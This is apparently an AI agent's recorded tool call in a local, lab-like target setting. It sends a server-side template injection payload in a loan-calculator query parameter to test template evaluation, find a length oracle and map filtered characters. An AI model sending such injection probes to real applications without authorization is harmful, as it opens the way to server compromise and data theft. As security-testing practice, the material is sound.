# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if 200+'549' then sum() with generator works enabling length oracle; if 200+'1549' then both sum and url_for defined; if 400 forbidden chars then brackets/specific patterns blocked","directly_call_identifier":"test_sum_and_url_for","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%if sum(1 for c in 'hello') == 5%}{%print(1)%}{%endif%}{%if url_for is defined%}{%print(2)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

